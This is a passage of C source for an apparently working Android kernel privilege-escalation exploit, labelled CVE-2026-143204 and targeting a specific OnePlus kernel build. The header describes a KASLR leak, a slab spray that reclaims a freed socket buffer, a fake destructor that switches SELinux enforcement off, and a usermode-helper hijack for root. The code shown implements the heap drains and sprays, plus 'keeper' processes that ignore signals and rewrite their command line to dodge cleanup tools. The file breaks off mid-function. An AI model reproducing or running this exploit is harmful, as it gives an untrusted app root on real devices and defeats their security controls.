/*
 * CVE-2026-143204 — Android/arm64 6.18.21 app-context adaptation.
 *
 * Target: Linux 6.18.21-android17-5-g5489049a8442-ab16881216-4k
 *         (OnePlus 16 / PYB110), untrusted_app_34 uid 10523, seccomp=1.
 *
 * Chain (all kernel facts come from the runtime flat-JSON profile):
 *   A. KASLR leak with vmsplice user page U in a kmalloc-2k pipe ring:
 *      MSG_PEEK exposes U's struct page * and user_page_pipe_buf_ops+slide;
 *      P = page_offset + PFN*PAGE_SIZE is U's kernel direct-map alias.
 *   B. blocked-sendmsg 512-byte control-buffer spray reclaims the stale
 *      skbuff_fclone_cache slab page (same 512B/32-obj/order-2 geometry as
 *      kmalloc-512); fake skb2 destructor sock_rmem_free subtracts 1 from
 *      selinux_state.enforcing (1 -> 0, word 0x101 -> 0x100).
 *   C. same reclaim with destructor sock_wfree -> sock_def_wakeup ->
 *      __wake_up -> aio_poll_wake -> queue_work_on -> fake
 *      call_usermodehelper_exec_work on controlled page P; the resulting
 *      user_mode_thread has root/full caps/no app seccomp and runs the
 *      helper (src/umh_ksu_helper.c), which directly invokes the manager's
 *      libksud.so late-load.  No ksyms_live.txt generation or private mount
 *      namespace/bind mount is needed on this target: the UMH process has
 *      full root capabilities and runs in the permissive window.
 *
 * Own implementation; upstream research by Hyunwoo Kim (@v4bel).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <linux/tcp.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/timerfd.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "profile.h"
#include "hybrid_143466.h"

#ifndef SPLICE_F_GIFT
#define SPLICE_F_GIFT 8
#endif
#ifndef __NR_vmsplice
#define __NR_vmsplice 75
#endif
#ifndef IPV6_2292PKTOPTIONS
#define IPV6_2292PKTOPTIONS 6
#endif
#ifndef IPV6_PKTINFO
#define IPV6_PKTINFO 50
#endif

/* Do not auto power-off on unexpected quarantine paths: park instead. */
#ifndef PHONE_SAFE
#define PHONE_SAFE 1
#endif

static struct cve143204_profile g_prof;

/* Read-only runtime view consumed by Stage B; populated only from --profile. */
const struct cve143204_profile *honor_profile_runtime(void)
{
	return &g_prof;
}

/* Defaults calibrated on the 6.18.21 PYB110 target (see exp/ logs). */
#define DEFAULT_FILTER_PAY 4000U
#define DEFAULT_OLD_LEN 1U
#define DEFAULT_DELAY_US 300U
#define DEFAULT_PREDRAIN 20000U
#define DEFAULT_SPARES   4096U
#define DEFAULT_SPARES_MAX 65536U

static unsigned char *pageA, *pageB, *pageU;
static int g_pageu_pin_pipe[2] = { -1, -1 };

/* Keep pageU's physical page (and therefore direct-map alias P) stable from
 * Stage A until the process parks.  No fork() may happen after this point. */
static int pageu_pin_hold(void)
{
	struct iovec iov;
	ssize_t r;

	if (g_pageu_pin_pipe[0] >= 0)
		return 0;
	if (pipe2(g_pageu_pin_pipe, O_CLOEXEC) != 0)
		return errno;
	iov.iov_base = pageU;
	iov.iov_len = 1;
	do {
		r = syscall(__NR_vmsplice, g_pageu_pin_pipe[1], &iov, 1,
			    SPLICE_F_GIFT);
	} while (r < 0 && errno == EINTR);
	if (r != 1) {
		int err = errno ? errno : EIO;

		(void)close(g_pageu_pin_pipe[0]);
		(void)close(g_pageu_pin_pipe[1]);
		g_pageu_pin_pipe[0] = g_pageu_pin_pipe[1] = -1;
		return err;
	}
	return 0;
}

int leak_fill_one_pipe(int fd)
{
	struct iovec iov[3];
	ssize_t r;

	iov[0].iov_base = pageA;
	iov[0].iov_len = 4096;
	iov[1].iov_base = pageB;
	iov[1].iov_len = 4096;
	iov[2].iov_base = pageU;
	iov[2].iov_len = 1;
	r = syscall(__NR_vmsplice, fd, iov, 3, SPLICE_F_GIFT);
	if (r != 8193) {
		fprintf(stderr, "vmsplice fd=%d r=%zd errno=%d\n", fd, r, errno);
		return -1;
	}
	return 0;
}

static int time_diag_enabled(void);
static void time_mark(const char *name);
struct slabinfo_stat {
	unsigned long active_objs;
	unsigned long num_objs;
	unsigned long objsize;
	unsigned long objperslab;
	unsigned long pagesperslab;
	unsigned long slabs;
};
static int slabinfo_read(const char *name, struct slabinfo_stat *out);

#include "race_61821.inc"

static int time_diag_enabled(void)
{
	const char *e = getenv("TIME_DIAG");

	return e != NULL && e[0] != '\0' && atoi(e) != 0;
}

static void time_mark(const char *name)
{
	if (time_diag_enabled())
		fprintf(stderr, "TMARK %s ns=%llu\n", name,
			(unsigned long long)monotonic_ns());
}

#define TMARK_SLOT(tag, slot) do { \
	if (time_diag_enabled()) \
		fprintf(stderr, "TMARK %s_%u ns=%llu\n", tag, (unsigned)(slot), \
			(unsigned long long)monotonic_ns()); \
} while (0)

/* --------------------------------------------------------------- keeper */
/* Hazardous sockets (Stage A aux.rx with the freed B skb linked in its
 * receive queue, purged/abandoned race victims whose OOO tree points at
 * stale skbs) must never be closed: __tcp_close()/tcp_v6_destroy_sock()
 * would walk the dangling links and oops, and CONFIG_PANIC_ON_OOPS turns
 * that into a reboot.  pause_retain() ignores catchable signals, but a
 * SIGKILL (or an unexpected exit) closes every fd in the process.  A tiny
 * detached keeper process holds duplicate references (SCM_RIGHTS) for all
 * hazardous fds, so losing the main process only drops its own reference
 * and never runs the socket destructor path. */
#define KEEPER_COUNT 3
static int g_keeper_sock[KEEPER_COUNT] = { -1, -1, -1 };
static pid_t g_keeper_pid[KEEPER_COUNT] = { -1, -1, -1 };
static int g_main_argc;
static char **g_main_argv;

static void raise_nofile_limit(void);

#define KEEPER_FD_BATCH 64U

static void keeper_child(int sock, int index)
{
	char name[16];
	int devnull;
	int i;

	snprintf(name, sizeof(name), "kfd-hold%d", index);
	raise_nofile_limit();
	(void)setsid();
	(void)prctl(PR_SET_PDEATHSIG, 0);
	(void)prctl(PR_SET_NAME, name, 0, 0, 0);
	/* Rewrite the inherited /proc/self/cmdline so cleanup tools that
	 * pkill the exploit's command line cannot hit the keepers.  The
	 * strings live in this process's private COW stack copy. */
	for (i = 0; i < g_main_argc && g_main_argv != NULL; i++) {
		char *arg = g_main_argv[i];
		size_t len;

		if (arg == NULL)
			break;
		len = strlen(arg);
		if (i == 0 && len >= 8) {
			memset(arg, 0, len);
			memcpy(arg, "kfdhold", 7);
		} else {
			memset(arg, 0, len);
		}
	}
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	(void)signal(SIGQUIT, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGALRM, SIG_IGN);
	(void)signal(SIGUSR1, SIG_IGN);
	(void)signal(SIGUSR2, SIG_IGN);
	(void)signal(SIGPIPE, SIG_IGN);
	(void)signal(SIGXCPU, SIG_IGN);
	(void)signal(SIGXFSZ, SIG_IGN);
	devnull = open("/dev/null", O_RDWR | O_CLOEXEC);
	if (devnull >= 0) {
		(void)dup2(devnull, 0);
		(void)dup2(devnull, 1);
		(void)dup2(devnull, 2);
		if (devnull > 2)
			(void)close(devnull);
	}
	{
		char ready = 'R';

		(void)send(sock, &ready, 1, MSG_NOSIGNAL);
	}
	for (;;) {
		char byte;
		struct iovec iov;
		struct msghdr msg;
		union {
			struct cmsghdr align;
			char buf[CMSG_SPACE(KEEPER_FD_BATCH * sizeof(int))];
		} control;
		ssize_t n;

		memset(&msg, 0, sizeof(msg));
		memset(&control, 0, sizeof(control));
		iov.iov_base = &byte;
		iov.iov_len = 1;
		msg.msg_iov = &iov;
		msg.msg_iovlen = 1;
		msg.msg_control = control.buf;
		msg.msg_controllen = sizeof(control.buf);
		n = recvmsg(sock, &msg, 0);
		if (n < 0 && errno == EINTR)
			continue;
		if (n <= 0)
			break;
		/* The kernel installs each received fd in this process; it stays
		 * open until the device reboots.  Never close these fds. */
	}
	/* Parent is gone (or closed the channel): stay parked forever so the
	 * held file references keep the hazardous sockets alive. */
	for (;;)
		(void)pause();
}

static void keeper_start(void)
{
	int i;

	if (g_keeper_sock[0] >= 0)
		return;
	for (i = 0; i < KEEPER_COUNT; i++) {
		int sv[2];
		pid_t pid;

		if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
			fprintf(stderr, "KEEPER_START_FAIL idx=%d errno=%d\n",
				i, errno);
			continue;
		}
		pid = fork();
		if (pid < 0) {
			fprintf(stderr, "KEEPER_FORK_FAIL idx=%d errno=%d\n",
				i, errno);
			(void)close(sv[0]);
			(void)close(sv[1]);
			continue;
		}
		if (pid == 0) {
			(void)close(sv[0]);
			keeper_child(sv[1], i);
			_exit(0);
		}
		(void)close(sv[1]);
		{
			struct pollfd pfd = { .fd = sv[0], .events = POLLIN };
			char ready = 0;
			int pr = poll(&pfd, 1, 2000);

			if (pr > 0)
				(void)recv(sv[0], &ready, 1, 0);
			g_keeper_sock[i] = (pr > 0 && ready == 'R') ?
				sv[0] : -1;
			if (g_keeper_sock[i] < 0)
				(void)close(sv[0]);
		}
		g_keeper_pid[i] = pid;
		fprintf(stderr, "KEEPER_READY idx=%d pid=%d ok=%d\n", i,
			(int)pid, g_keeper_sock[i] >= 0);
	}
}

/* Returns 1 only if every batch was accepted by at least one keeper.
 * Callers that close their local copy of a hazardous fd set (decoy_park /
 * decoy_dispose_after_purge) must leave it open when this returns 0: a
 * failed SCM_RIGHTS send means no independent reference exists and closing
 * locally could run the socket destructor over dangling queue/tree state. */
static int keeper_hold_fds(const int *fds, unsigned int count)
{
	unsigned int off = 0;
	int any_available = 0;
	int all_held = 1;

	if (fds == NULL || count == 0)
		return 0;
	{
		unsigned int j;

		for (j = 0; j < KEEPER_COUNT; j++)
			if (g_keeper_sock[j] >= 0)
				any_available = 1;
	}
	if (!any_available)
		return 0;
	while (off < count) {
		unsigned int n = count - off;
		unsigned int j;
		int batch_held = 0;
		char byte = 'H';
		struct iovec iov;
		struct msghdr msg;
		union {
			struct cmsghdr align;
			char buf[CMSG_SPACE(KEEPER_FD_BATCH * sizeof(int))];
		} control;
		struct cmsghdr *cmsg;

		if (n > KEEPER_FD_BATCH)
			n = KEEPER_FD_BATCH;
		for (j = 0; j < KEEPER_COUNT; j++) {
			ssize_t sent;

			if (g_keeper_sock[j] < 0)
				continue;
			memset(&msg, 0, sizeof(msg));
			memset(&control, 0, sizeof(control));
			iov.iov_base = &byte;
			iov.iov_len = 1;
			msg.msg_iov = &iov;
			msg.msg_iovlen = 1;
			msg.msg_control = control.buf;
			msg.msg_controllen = CMSG_SPACE(n * sizeof(int));
			cmsg = CMSG_FIRSTHDR(&msg);
			cmsg->cmsg_level = SOL_SOCKET;
			cmsg->cmsg_type = SCM_RIGHTS;
			cmsg->cmsg_len = CMSG_LEN(n * sizeof(int));
			memcpy(CMSG_DATA(cmsg), fds + off, n * sizeof(int));
			do {
				sent = sendmsg(g_keeper_sock[j], &msg,
					       MSG_NOSIGNAL);
			} while (sent < 0 && errno == EINTR);
			if (sent != 1) {
				fprintf(stderr,
					"KEEPER_HOLD_FAIL idx=%u count=%u errno=%d\n",
					j, n, errno);
			} else {
				batch_held = 1;
			}
		}
		if (!batch_held)
			all_held = 0;
		off += n;
	}
	return all_held;
}

static void keeper_hold_fd(int fd)
{
	if (fd < 0)
		return;
	(void)keeper_hold_fds(&fd, 1U);
}

/* Non-static bridge for hybrid_143466.c.  Used after all write-primitive
 * closes are done: remaining stale-pinet6 child sockets must be duplicated
 * into the detached keepers so parent exit / force-stop only drops the
 * parent's own reference and never runs inet6_cleanup_sock on them. */
int uar_61821_keeper_hold_fds(const int *fds, unsigned int count)
{
	return keeper_hold_fds(fds, count);
}

static bool keeper_available(void)
{
	return g_keeper_sock[0] >= 0;
}

/* ------------------------------------------------------------------ util */

static inline void put_u32_le(unsigned char *p, size_t off, uint32_t v)
{
	memcpy(p + off, &v, 4);
}

static inline void put_u64_le(unsigned char *p, size_t off, uint64_t v)
{
	memcpy(p + off, &v, 8);
}

/* Returns the numeric value in /sys/fs/selinux/enforce (usually 0 or 1),
 * -3 if selinuxfs access is denied (the normal app-domain view under
 * Enforcing), -1 for other read failures, or -2 for an unexpected/corrupted
 * value (for example 255 produced by subtracting 1 from an already-zero
 * bool word in selinux_state). */
static int read_enforce_value(void)
{
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	char buf[16];
	ssize_t n;
	char *end = NULL;
	long v;
	int saved_errno;

	if (fd < 0) {
		saved_errno = errno;
		/* Under Enforcing, untrusted_app cannot open selinuxfs.  Report
		 * that separately from a generic error: it implies enforce!=0. */
		if (saved_errno == EACCES || saved_errno == EPERM)
			return -3;
		return -1;
	}
	n = read(fd, buf, sizeof(buf) - 1);
	saved_errno = errno;
	close(fd);
	if (n <= 0) {
		if (saved_errno == EACCES || saved_errno == EPERM)
			return -3;
		return -1;
	}
	buf[n] = 0;
	errno = 0;
	v = strtol(buf, &end, 10);
	if (end == buf || errno != 0 || v < 0 || v > 255)
		return -2;
	return (int)v;
}

static int read_enforce(void)
{
	int v = read_enforce_value();

	return v == 0 ? 0 : 1;
}

static int cpu_usable2(int cpu)
{
	cpu_set_t s;

	if (getenv("UAR_NO_PIN") || getenv("UAR_FORCE_SPREAD"))
		return 1;
	CPU_ZERO(&s);
	CPU_SET(cpu, &s);
	return sched_setaffinity(0, sizeof(s), &s) == 0;
}

static int choose_cpu2(const int *pref, int count, bool used[8])
{
	int i;

	for (i = 0; i < count; i++) {
		int c = pref[i];

		if (c < 0 || c >= 8 || used[c] || !cpu_usable2(c))
			continue;
		used[c] = true;
		return c;
	}
	return -1;
}

static struct sock_filter *step_build_filter2(unsigned int pay_count,
					      unsigned int *length)
{
	unsigned int total = pay_count + 14U;
	unsigned int index = 0, jump_over_hot, classifier;
	struct sock_filter *p = calloc(total, sizeof(*p));

	if (!p)
		return NULL;
	p[index++] = (struct sock_filter){ BPF_LD | BPF_B | BPF_ABS, 0, 0, 12 };
	p[index++] = (struct sock_filter){ BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4 };
	p[index++] = (struct sock_filter){ BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2 };
	p[index++] = (struct sock_filter){ BPF_MISC | BPF_TAX, 0, 0, 0 };
	p[index++] = (struct sock_filter){ BPF_LD | BPF_W | BPF_LEN, 0, 0, 0 };
	p[index++] = (struct sock_filter){ BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0 };
	p[index++] = (struct sock_filter){ BPF_RET | BPF_K, 0, 0, UINT32_MAX };
	p[index++] = (struct sock_filter){ BPF_LD | BPF_B | BPF_IND, 0, 0, 0 };
	p[index++] = (struct sock_filter){ BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P' };
	jump_over_hot = index++;
	for (unsigned int i = 0; i < pay_count; i++)
		p[index++] = (struct sock_filter){ BPF_LD | BPF_W | BPF_ABS, 0, 0,
						   SKF_AD_OFF + SKF_AD_PAY_OFFSET };
	p[index++] = (struct sock_filter){ BPF_RET | BPF_K, 0, 0, UINT32_MAX };
	classifier = index;
	p[jump_over_hot] = (struct sock_filter){ BPF_JMP | BPF_JA, 0, 0,
						 (uint32_t)(classifier - jump_over_hot - 1U) };
	p[index++] = (struct sock_filter){ BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L' };
	p[index++] = (struct sock_filter){ BPF_RET | BPF_K, 0, 0, 0 };
	p[index++] = (struct sock_filter){ BPF_RET | BPF_K, 0, 0, UINT32_MAX };
	if (index != total) {
		free(p);
		return NULL;
	}
	*length = total;
	return p;
}

/* ------------------------------------------------------- kmalloc-512 drain */

struct predrain_ctx {
	int *fds;
	unsigned int n;
	int *spares;
	unsigned int nspares;
	unsigned char opt[448];
};

static struct predrain_ctx g_persistent_drain;

static void build_txopt_cmsg(unsigned char opt[448])
{
	uint64_t len;
	uint32_t lvl, typ;

	memset(opt, 0, 448);
	/* cmsg 1: IPV6_PKTINFO (36 bytes) */
	len = 36;
	put_u64_le(opt, 0, len);
	lvl = IPPROTO_IPV6;
	typ = IPV6_PKTINFO;
	put_u32_le(opt, 8, lvl);
	put_u32_le(opt, 12, typ);
	/* cmsg 2: level 0, ignored, consumes the remaining 408 bytes. */
	len = 408;
	put_u64_le(opt, 40, len);
	put_u32_le(opt, 48, 0);
	put_u32_le(opt, 52, 0);
}

static int make_opt_socket(void)
{
	int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);

	return fd;
}

static int apply_txopt(int fd, const unsigned char opt[448])
{
	if (setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, opt, 448) != 0)
		return errno;
	return 0;
}

struct drain_build_arg {
	int *fds;
	unsigned int start;
	unsigned int end;
	int cpu;
	const unsigned char *opt;
	int error;
};

static void *drain_build_worker(void *opaque)
{
	struct drain_build_arg *w = opaque;
	unsigned int i;

	if (w->cpu >= 0)
		(void)pin_current_thread(w->cpu);
	for (i = w->start; i < w->end; i++) {
		int fd = make_opt_socket();
		int err;

		if (fd < 0) {
			w->error = errno;
			break;
		}
		w->fds[i] = fd;
		err = apply_txopt(fd, w->opt);
		if (err != 0) {
			w->error = err;
			break;
		}
	}
	return NULL;
}

static int drain_build_parallel(int *fds, unsigned int start,
				unsigned int end, const int *cpus,
				unsigned int ncpu, const unsigned char *opt)
{
	unsigned int n = end - start;
	unsigned int nthreads = ncpu;
	unsigned int k;
	struct drain_build_arg args[8];
	pthread_t tids[8];
	int created[8];
	int first_error = 0;

	if (n == 0)
		return 0;
	if (nthreads == 0U)
		nthreads = 1U;
	if (nthreads > 8U)
		nthreads = 8U;
	if (nthreads > n)
		nthreads = n;
	for (k = 0; k < nthreads; k++) {
		memset(&args[k], 0, sizeof(args[k]));
		args[k].fds = fds;
		args[k].start = start + n * k / nthreads;
		args[k].end = start + n * (k + 1U) / nthreads;
		args[k].cpu = cpus != NULL && ncpu != 0U ?
			cpus[k % ncpu] : (int)(k % 8U);
		args[k].opt = opt;
		created[k] = pthread_create(&tids[k], NULL,
					    drain_build_worker, &args[k]) == 0;
		if (!created[k])
			drain_build_worker(&args[k]);
	}
	for (k = 0; k < nthreads; k++) {
		if (created[k])
			(void)pthread_join(tids[k], NULL);
		if (first_error == 0 && args[k].error != 0)
			first_error = args[k].error;
	}
	return first_error;
}


/* Raise the soft fd limit to the hard limit before opening the large socket
 * pools (32768-object spray, persistent drain, guard pool).  adb shell starts
 * with RLIMIT_NOFILE soft 32768, which cannot hold even the spray set. */
static void raise_nofile_limit(void)
{
	struct rlimit limit;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		(void)setrlimit(RLIMIT_NOFILE, &limit);
	}
}

static void predrain_destroy(struct predrain_ctx *pc)
{
	unsigned int i;

	if (pc->fds) {
		for (i = 0; i < pc->n; i++)
			if (pc->fds[i] >= 0)
				close(pc->fds[i]);
		free(pc->fds);
		pc->fds = NULL;
	}
	pc->n = 0;
	if (pc->spares) {
		for (i = 0; i < pc->nspares; i++)
			if (pc->spares[i] >= 0)
				close(pc->spares[i]);
		free(pc->spares);
		pc->spares = NULL;
	}
	pc->nspares = 0;
}

static int predrain_prepare(struct predrain_ctx *pc)
{
	unsigned int drain = DEFAULT_PREDRAIN, spares = DEFAULT_SPARES;
	const char *e;
	unsigned int i;

	memset(pc, 0, sizeof(*pc));
	build_txopt_cmsg(pc->opt);
	if ((e = getenv("PREDRAIN")))
		drain = (unsigned int)strtoul(e, NULL, 0);
	if ((e = getenv("SPARES")))
		spares = (unsigned int)strtoul(e, NULL, 0);
	pc->fds = calloc(drain ? drain : 1, sizeof(int));
	pc->spares = calloc(spares ? spares : 1, sizeof(int));
	if (!pc->fds || !pc->spares) {
		predrain_destroy(pc);
		return ENOMEM;
	}
	for (i = 0; i < drain; i++)
		pc->fds[i] = -1;
	for (i = 0; i < spares; i++)
		pc->spares[i] = -1;
	for (i = 0; i < drain; i++) {
		int fd = make_opt_socket();
		int err;

		if (fd < 0) {
			err = errno;
			predrain_destroy(pc);
			return err;
		}
		pc->fds[i] = fd;
		pc->n++;
		err = apply_txopt(fd, pc->opt);
		if (err) {
			predrain_destroy(pc);
			return err;
		}
	}
	for (i = 0; i < spares; i++) {
		int fd = make_opt_socket();

		if (fd < 0) {
			int err = errno;

			predrain_destroy(pc);
			return err;
		}
		pc->spares[i] = fd;
		pc->nspares++;
	}
	fprintf(stderr, "PREDRAIN_READY drain=%u spares=%u\n", pc->n,
		pc->nspares);
	return 0;
}

/* Configure the pre-created spare sockets just before the race.  This
 * absorbs any kmalloc-512 objects freed during guard setup so that the
 * post-purge sendmsg spray must request fresh order-2 slabs from the
 * buddy allocator. */
static int predrain_topup(struct predrain_ctx *pc)
{
	unsigned int i;

	for (i = 0; i < pc->nspares; i++) {
		int err = apply_txopt(pc->spares[i], pc->opt);

		if (err)
			return err;
	}
	fprintf(stderr, "PREDRAIN_TOPOUT spares=%u\n", pc->nspares);
	return 0;
}

/* Persistent kmalloc-512 drain pool used by the Stage B/C slot loop.
 *
 * The ipv6_txoptions objects are released with kfree_rcu() when a socket
 * is closed.  The earlier per-slot predrain_destroy() therefore returned
 * 24k kmalloc-512 objects asynchronously during the *next* slot's race;
 * the post-purge 8192-object spray then consumed those recycled free
 * objects instead of requesting fresh order-2 slabs from buddy and never
 * reclaimed the freshly freed fclone page (panic in rb_next).  Keep every
 * drain/topup socket alive for the lifetime of the process so kmalloc-512
 * stays packed and the spray must allocate fresh slabs. */
static int predrain_prepare_persistent(struct predrain_ctx *pc,
				       const int *cpus, unsigned int ncpu)
{
	unsigned long drain = DEFAULT_PREDRAIN;
	const char *e;
	unsigned int i;
	unsigned int chunk;

	memset(pc, 0, sizeof(*pc));
	build_txopt_cmsg(pc->opt);
	if ((e = getenv("PREDRAIN")))
		drain = strtoul(e, NULL, 0);
	if (drain == 0)
		drain = 1;
	pc->fds = calloc(drain, sizeof(int));
	if (!pc->fds)
		return ENOMEM;
	for (i = 0; i < drain; i++)
		pc->fds[i] = -1;
	(void)chunk;
	(void)i;
	pc->n = drain;
	{
		int err = drain_build_parallel(pc->fds, 0U, drain, cpus,
					       ncpu, pc->opt);

		if (err != 0) {
			predrain_destroy(pc);
			return err;
		}
	}
	fprintf(stderr, "PREDRAIN_READY drain=%u spares=0 persistent=1\n",
		pc->n);
	return 0;
}

static int predrain_topup_persistent(struct predrain_ctx *pc,
				     const int *cpus, unsigned int ncpu)
{
	unsigned long spares = DEFAULT_SPARES;
	unsigned long spares_max = DEFAULT_SPARES_MAX;
	const char *e;
	unsigned int i;
	unsigned int chunk;
	int *grown;

	if ((e = getenv("SPARES")))
		spares = strtoul(e, NULL, 0);
	if ((e = getenv("SPARES_MAX")))
		spares_max = strtoul(e, NULL, 0);
	if (spares == 0) {
		fprintf(stderr, "PREDRAIN_TOPOUT spares=0\n");
		return 0;
	}
	/* Bound the persistent spare pool: without a cap, every stage adds
	 * another 4096 sockets (up to 96 stages would retain ~393k fds and
	 * txopt objects).  SPARES_MAX=0 disables the cap. */
	if (spares_max != 0) {
		unsigned long room = pc->nspares < spares_max ?
			spares_max - pc->nspares : 0;

		if (room == 0) {
			fprintf(stderr,
				"PREDRAIN_TOPOUT capped total=%u max=%lu\n",
				pc->nspares, spares_max);
			return 0;
		}
		if (spares > room)
			spares = room;
	}
	grown = realloc(pc->spares,
			(pc->nspares + spares) * sizeof(int));
	if (grown == NULL)
		return ENOMEM;
	pc->spares = grown;
	(void)chunk;
	(void)i;
	{
		unsigned int base = pc->nspares;
		unsigned int j;

		for (j = 0; j < spares; j++)
			pc->spares[base + j] = -1;
		{
			int err = drain_build_parallel(pc->spares, base,
						       base + spares,
						       cpus, ncpu, pc->opt);

			if (err != 0) {
				pc->nspares = base + spares;
				return err;
			}
		}
		pc->nspares = base + spares;
	}
	fprintf(stderr, "PREDRAIN_TOPOUT spares=%lu total=%u\n",
		spares, pc->nspares);
	return 0;
}

/* ------------------------------------------ IPV6_2292PKTOPTIONS fake spray */
/*
 * Reclaim the stale skbuff_fclone_cache object (512 B, 32 objects per
 * order-2 slab) as a kmalloc-512 ipv6_txoptions object.  IPV6_2292PKTOPTIONS
 * allocates sizeof(struct ipv6_txoptions) + 448 = 512 B and copies the
 * 448-byte option buffer at object + 0x40.  That buffer is parsed as a
 * cmsg stream (one IPV6_PKTINFO cmsg followed by one ignored level-0 cmsg
 * whose 392-byte body is unvalidated), so both the fake sk_buff2 at the
 * stale pointer offset and fclone_ref live inside user-controlled bytes.
 *
 * Guard draining frees up to ~40 order-2 skbuff_fclone_cache slabs on the
 * q CPU.  The earlier 512-per-CPU blocked-sendmsg ctl_buf spray covered
 * only 16 slabs per CPU and missed the stale page often enough to panic
 * in connect(AF_UNSPEC) -> tcp_disconnect -> skb_rbtree_purge -> rb_next.
 * We now apply 8192 fake txopts per reclaim CPU (256 slabs/CPU) on
 * pre-created sockets, covering every freed fclone slab on each CPU.
 */
#define SPRAY_PER_CPU 24576U
#define SPRAY_TOTAL (SPRAY_PER_CPU * FULL_RECLAIM_CPU_COUNT)
/* Fire most of the txopt fake spray BEFORE the reverse post-guard drain so
 * the q_cpu order-2 free lists are drained down first; the stale fclone
 * slab page then lands at the head of a shallow free list instead of being
 * buried behind thousands of existing order-2 blocks or merged into a
 * higher order block.  The post-drain remainder catches the freshly freed
 * stale page immediately (and any residual free blocks). */
#define SPRAY_PRE_DRAIN_COUNT 65536U
#define SPRAY_POST_DRAIN_COUNT (SPRAY_TOTAL - SPRAY_PRE_DRAIN_COUNT)
#define SPRAY_OPT_LEN (honor_profile_runtime()->honor_spray_optlen)

static int spray_fds[SPRAY_TOTAL];

struct spray_build_arg {
	unsigned int start;
	unsigned int end;
	int cpu;
	int error;
};

static void *spray_build_worker(void *opaque)
{
	struct spray_build_arg *w = opaque;
	unsigned int i;

	if (w->cpu >= 0)
		(void)pin_current_thread(w->cpu);
	for (i = w->start; i < w->end; i++) {
		int fd = make_opt_socket();

		if (fd < 0) {
			w->error = errno;
			break;
		}
		spray_fds[i] = fd;
	}
	return NULL;
}
static int spray_cpus[FULL_RECLAIM_CPU_COUNT];
static unsigned char spray_ctl[4096] __attribute__((aligned(64)));
static int spray_active;
static bool spray_fds_live;
static int *retired_spray_fds;
static size_t retired_spray_count, retired_spray_cap;

/* Retain the fd numbers of harmless leak-drain sockets so pause_retain()
 * can release them before parking forever. */
static int *kept_drain_fds;
static size_t kept_drain_count, kept_drain_cap;

static void retain_leak_drain_fds(int *fds, unsigned int count)
{
	size_t need = kept_drain_count + count;

	if (need > kept_drain_cap) {
		size_t cap = kept_drain_cap ? kept_drain_cap * 2 : 4096;
		int *grown;

		while (cap < need)
			cap *= 2;
		grown = realloc(kept_drain_fds, cap * sizeof(*grown));
		if (grown == NULL) {
			/* Cannot track: keep fds open rather than disturb
			 * an in-progress leak attempt. */
			free(fds);
			return;
		}
		kept_drain_fds = grown;
		kept_drain_cap = cap;
	}
	if (count != 0)
		memcpy(kept_drain_fds + kept_drain_count, fds,
		       count * sizeof(*fds));
	kept_drain_count = need;
	free(fds);
}

static void spray_close_all(void)
{
	unsigned int i;

	if (spray_fds_live) {
		for (i = 0; i < SPRAY_TOTAL; i++) {
			if (spray_fds[i] >= 0)
				(void)close(spray_fds[i]);
			spray_fds[i] = -1;
		}
		spray_fds_live = false;
	}
	if (retired_spray_fds != NULL) {
		for (i = 0; i < retired_spray_count; i++)
			if (retired_spray_fds[i] >= 0)
				(void)close(retired_spray_fds[i]);
		free(retired_spray_fds);
		retired_spray_fds = NULL;
		retired_spray_count = 0;
		retired_spray_cap = 0;
	}
	spray_active = 0;
}

static void spray_teardown(void)
{
	if (!spray_active)
		return;
	spray_close_all();
}

/* Keep sprayed sockets and their txopt objects alive after a destructive
 * purge: one object was consumed as the fake skb, and closing the whole
 * set would free thousands of kmalloc-512 objects through RCU callbacks
 * during the next stage's reclaim window. */
static void spray_retire(void)
{
	if (!spray_active)
		return;
	spray_active = 0;
}

static int spray_prepare(const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;
	int err = 0;

	raise_nofile_limit();
	if (spray_active)
		spray_teardown();
	else if (spray_fds_live) {
		/* Retired spray set from an abandoned attempt: remember its
		 * fds so pause_retain() can release them later. */
		int *grown = realloc(retired_spray_fds,
				     (retired_spray_count + SPRAY_TOTAL) *
				     sizeof(*grown));

		if (grown != NULL) {
			retired_spray_fds = grown;
			for (i = 0; i < SPRAY_TOTAL; i++) {
				if (spray_fds[i] >= 0)
					retired_spray_fds[retired_spray_count++] =
						spray_fds[i];
			}
		} else {
			fprintf(stderr,
				"SPRAY_RETIRED_NOMEM closing=%u retired=%zu\n",
				SPRAY_TOTAL, retired_spray_count);
			for (i = 0; i < SPRAY_TOTAL; i++)
				if (spray_fds[i] >= 0)
					(void)close(spray_fds[i]);
		}
		spray_fds_live = false;
	}
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++)
		spray_cpus[i] = reclaim_cpus[i];
	for (i = 0; i < SPRAY_TOTAL; i++)
		spray_fds[i] = -1;
	{
		unsigned int nthreads = 8U;
		unsigned int k;
		struct spray_build_arg args[8];
		pthread_t tids[8];
		int created[8];

		for (k = 0; k < nthreads; k++) {
			memset(&args[k], 0, sizeof(args[k]));
